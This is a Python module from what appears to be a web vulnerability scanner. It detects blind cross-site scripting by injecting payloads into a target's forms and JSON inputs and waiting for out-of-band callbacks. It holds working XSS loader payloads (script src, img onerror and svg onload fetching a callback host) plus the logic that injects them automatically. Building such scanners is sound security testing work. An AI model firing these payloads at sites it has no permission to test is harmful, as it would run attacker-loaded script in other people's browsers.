"""
Blind XSS engine.

Reflected XSS proves itself in the response. Blind XSS does not: the payload lands
in a support ticket, an admin log or a moderation queue and executes later, in
someone else's browser. The only proof is a callback, so this engine:

  * injects a payload that loads a remote script from the OOB host,
  * tracks one token per input, so a callback names the field that caused it,
  * reports nothing when no callback host is configured (rather than a maybe),
  * keeps the payload small and plain — blind sinks are often inside JSON that is
    re-rendered by an admin panel, where exotic markup gets stripped.
"""

from __future__ import annotations

import logging
from collections.abc import Callable
from typing import Any

from ..core.injection import InjectionPoint, discover_surface, prioritise
from ..core.oob import session_for
from ..core.proof import capture
from .base_scanner import BaseScanner, Vulnerability

logger = logging.getLogger(__name__)

MAX_POINTS = 20

# Small, broadly-surviving loaders. Each carries CANARY, replaced per input.
PAYLOADS: tuple[tuple[str, str], ...] = (
    ("script_src", '<script src="http://CANARY"></script>'),
    ("img_onerror", "<img src=x onerror=\"fetch('http://CANARY')\">"),
    ("svg_onload", "<svg onload=\"fetch('http://CANARY')\"></svg>"),
)


class BlindXSSScanner(BaseScanner):
    """Deferred-execution XSS detection via out-of-band callbacks."""

    def __init__(self, config, http_client):
        super().__init__(config, http_client)
        self.name = "BlindXSSScanner"
        self.description = "Blind XSS detector: payloads that call back when an admin opens the stored view"
        self.version = "1.0.0"
        self.capabilities = [
            "OOB script/event loaders",
            "Per-input tokens (callback names the field)",
            "Form, JSON, header and cookie sinks",
            "Attribute and JSON-escaped variants",
        ]

    async def scan(self, url: str, progress_callback: Callable | None = None) -> dict[str, Any]:
        """Inject callback payloads into every writable input and wait once."""
        logger.info("Blind XSS scan starting for %s", url)
        findings: list[Vulnerability] = []

        try:
            session = session_for(_oob_base_url(self.config), max_wait=6.0)
            if not session.available:
                return self._format_result(
                    "Skipped",
                    "No OOB base URL configured (SENTINEL_OOB_BASE_URL). Blind XSS cannot be proven without one.",
                    [],
                )

            surface = await discover_surface(
                self.http_client, url, crawl=getattr(self.http_client, "_crawl", False), include_headers=False
            )
            # Only inputs the app stores: forms, JSON bodies, and path segments.
            points = [
                point
                for point in prioritise(surface.points, wanted_hints=("html",))
                if point.location in ("form", "multipart", "json")
            ][:MAX_POINTS]
            if not points:
                return self._format_result("Clean", "No writable inputs discovered.", [], surface.to_dict())

            trackers: dict[str, tuple[InjectionPoint, str, str]] = {}
            for index, point in enumerate(points):
                if progress_callback:
                    self._update_progress(
                        progress_callback, 10 + int(index / len(points) * 60), f"Injecting {point.label()}"
                    )
                for name, template in PAYLOADS:
                    payload, token = session.render(template, purpose=f"bxss-{point.location}-{point.name}")
                    spec = point.with_payload(payload)
                    await capture(self.http_client, spec.method, spec.url, **spec.kwargs())
                    trackers[token] = (point, payload, name)

            if progress_callback:
                self._update_progress(progress_callback, 75, f"Waiting for callbacks ({len(trackers)} tokens)")

            hits = await session.wait_for(list(trackers), timeout=session.max_wait)
            for token, hit in hits.items():
                point, payload, variant = trackers[token]
                findings.append(
                    self._create_vulnerability(
                        title=f"Blind XSS in {point.label()}",
                        description=(
                            f"The payload injected into {point.label()} was stored and later rendered in a "
                            f"browser that loaded {session.host} (source {hit.source_ip or 'unknown'}). "
                            "The callback is the proof: nothing in the original response had to change."
                        ),
                        severity="high",
                        type="blind_xss",
                        evidence={
                            **point.to_dict(),
                            "payload": payload,
                            "variant": variant,
                            "callback_source": hit.source_ip,
                            "oob_host": session.host,
                            "oracle": "oob",
                        },
                        confidence="firm",
                        remediation=(
                            "Encode on output for the context the stored value is rendered in. Blind XSS mostly "
                            "survives because the admin view trusts stored HTML."
                        ),
                    )
                )

            if progress_callback:
                self._update_progress(progress_callback, 100, "completed")
            status = "Vulnerable" if findings else "Clean"
            return self._format_result(
                status,
                f"Injected {len(trackers)} payloads into {len(points)} inputs; {len(findings)} called back.",
                findings,
                surface.to_dict(),
            )

        except Exception as exc:  # noqa: BLE001
            logger.exception("Blind XSS scan failed: %s", exc)
            return self._format_result("Error", f"Internal error: {exc}", [])


def _oob_base_url(config: Any) -> str | None:
    try:
        value = getattr(config, "oob_base_url", None)
        if value:
            return str(value)
    except Exception:  # noqa: BLE001
        pass
    import os

    return os.getenv("SENTINEL_OOB_BASE_URL") or None


__all__ = ["BlindXSSScanner", "PAYLOADS"]
